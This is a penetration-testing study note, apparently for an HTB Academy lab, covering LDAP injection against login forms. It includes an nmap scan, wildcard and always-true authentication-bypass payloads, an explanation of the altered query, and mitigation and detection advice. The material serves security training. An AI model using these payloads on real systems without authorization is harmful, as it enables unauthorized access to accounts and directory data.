---
tags:
  - cpts
  - penetration-testing
  - ldap-injection-attacks
date: "2023-11-09"
status: complete
difficulty: intermediate
---
---

---

# 🔍 LDAP Injection Attacks

> [!ABSTRACT] Objective
> Exploit LDAP injection vulnerabilities in web applications to bypass authentication and access sensitive directory information.

> [!INFO] Overview
> **LDAP Injection** attacks target web applications that use **LDAP (Lightweight Directory Access Protocol)** for authentication or user management. By injecting special characters into LDAP queries, attackers can bypass authentication and manipulate directory searches.

---

## 🧪 HTB Academy Lab Solution

> [!SUCCESS] Lab: Authentication Bypass
> **Question:** "After bypassing the login, what is the website 'Powered by'?"

> [!EXAMPLE] Step 1: Service Discovery
> ```bash
> # Nmap scan to identify services
> nmap -p- -sC -sV --open --min-rate=1000 TARGET
> 
> # Expected results:
> # 80/tcp  open  http    Apache httpd 2.4.41 (Ubuntu)
> # 389/tcp open  ldap    OpenLDAP 2.2.X - 2.3.X
> ```

> [!EXAMPLE] Step 2: LDAP Injection Attack
> ```bash
> # Navigate to login page
> # URL: http://TARGET/
> 
> # LDAP injection payloads for authentication bypass:
> Username: *
> Password: *
> 
> # Alternative payloads:
> Username: admin
> Password: *
> 
> Username: *
> Password: password
> ```

> [!CHECK] Step 3: Post-Authentication Analysis
> After successful login bypass, examine the page source. Look for "Powered by" information in:
> - Page footer
> - HTML comments  
> - HTTP headers
> - About/version pages
> 
> **Expected Answer:** Framework/CMS name from "Powered by" text *(extract from bypassed page)*

---

## ⚔️ LDAP Injection Techniques

> [!INFO] Common Injection Characters
> ```text
> # Special LDAP characters for injection
> *       # Wildcard - matches any number of characters
> ( )     # Parentheses - group expressions  
> |       # Logical OR operator
> &       # Logical AND operator
> ```

> [!EXAMPLE] Authentication Bypass Payloads
> ```text
> # Wildcard injection
> Username: *
> Password: *
> 
> # Always-true conditions  
> Username: (cn=*)
> Password: anything
> 
> Username: (objectClass=*)
> Password: anything
> ```

> [!ATTENTION] Query Structure Manipulation
> Understanding how the backend query changes is critical for crafting advanced payloads.
> 
> **Original LDAP query:**
> ```text
> (&(objectClass=user)(sAMAccountName=$username)(userPassword=$password))
> ```
> 
> **Injected query with `*`:**
> ```text
> (&(objectClass=user)(sAMAccountName=*)(userPassword=*))
> # Result: Matches any user with any password
> ```

---

## 🧠 Technical Details

> [!INFO] LDAP Query Components
> ```text
> # Standard authentication query structure
> (&(objectClass=user)(uid=$username)(userPassword=$password))
> 
> # Components:
> # & = AND operator
> # objectClass=user = filter for user objects
> # uid=$username = username field
> # userPassword=$password = password field
> ```

> [!CHECK] Injection Points
> - **Username fields** - Primary injection vector
> - **Password fields** - Secondary injection vector  
> - **Search filters** - Advanced injection opportunities
> - **DN parameters** - Distinguished Name manipulation

> [!INFO] Vulnerable Applications
> - **Web portals** using LDAP authentication
> - **Enterprise applications** with AD integration
> - **Custom applications** with poor input validation
> - **Legacy systems** without proper sanitization

---

## 💥 Impact Assessment

> [!DANGER] Authentication Bypass
> - **Unauthorized access** to protected resources
> - **Administrative privilege escalation**
> - **User account enumeration**
> - **Directory information disclosure**

> [!DANGER] Information Disclosure
> - **User credentials** and attributes
> - **Organizational structure** data
> - **Group memberships** and permissions
> - **System configuration** details

> [!DANGER] Attack Escalation
> - **Lateral movement** through directory services
> - **Privilege escalation** via group membership
> - **Data exfiltration** from LDAP directory
> - **Further application compromise**

---

## 🛡️ Detection & Mitigation

> [!CHECK] Prevention
> - **Input validation** - Sanitize all user inputs
> - **Parameterized queries** - Use prepared statements
> - **Least privilege** - Limit LDAP service account permissions
> - **Escape special characters** - Remove LDAP metacharacters

> [!CHECK] Detection
> - **Log analysis** - Monitor for LDAP query anomalies
> - **Authentication monitoring** - Track failed/successful logins
> - **Input validation testing** - Regular security assessments

> [!TLDR] Pro Tip
> LDAP injection is often overlooked compared to SQL injection, but it's equally dangerous in enterprise environments with Active Directory integration. **Always test authentication forms with wildcard characters (`*`)** when you identify an LDAP backend.